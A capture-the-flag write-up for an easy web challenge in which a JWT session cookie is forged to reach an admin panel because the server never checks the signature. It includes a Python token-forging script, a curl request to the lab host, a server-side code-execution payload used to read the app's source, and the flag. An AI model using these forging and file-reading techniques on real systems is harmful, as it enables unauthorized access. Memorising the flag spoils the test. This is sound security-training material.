# EduLab - Ascenso a Administrador

**Category:** Web  
**Points:** 100  
**Difficulty:** easy  
**Date solved:** 2026-12-01  
**Connection:** http://chals.tropicalhunters.com:9015  

## Challenge statement

Inside the EduLab campus, a student's session is stored in a JWT cookie whose user_level field states the role. The admin panel at /admin is only visible to administrators. Check how the server validates that token and get into the admin panel.

## Status

Solved. Full technical write-up below.

## Analysis

The EduLab session is a JWT stored in the `edulab_token` cookie, with a plain
`header.payload.signature` structure and a `user_level` field in the payload. The
`/admin` route checks that field but, like `/api/grades/{id}`, never verifies the JWT
signature before trusting the payload. Early attempts at `alg: none` (and case variants),
custom headers, and `kid` injection failed, and brute-forcing the HMAC secret offline
also failed. The real admin check was found by reusing the SSTI/RCE from the
certificate-preview challenge (`EduLab - Certificado a la Medida`) to read the compiled
server source directly:

```
process.mainModule.require('fs').readFileSync('/app/.next/server/app/admin/page.js', 'utf8')
```

which revealed the literal comparison `a?.user_level !== "administrador"`, the Spanish
word, not `"admin"` as every earlier forged token had assumed.

## Exploitation

Forge a token with the correct `user_level` value and an arbitrary signature; the server
never checks it:

```python
import base64, json

def b64e(obj):
    s = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(s).rstrip(b"=").decode()

header = {"alg": "HS256", "typ": "JWT"}
payload = {"sub": "1001", "username": "ana", "user_level": "administrador"}
token = f"{b64e(header)}.{b64e(payload)}.garbage"
print(token)
```

```bash
curl -s -b "edulab_token=<forged token>" "http://chals.tropicalhunters.com:9015/admin"
```

The admin panel renders directly, with the flag embedded in the page.

## Flag

```
TH{jwt_s1n_f1rma_alumno_es_admin}
```
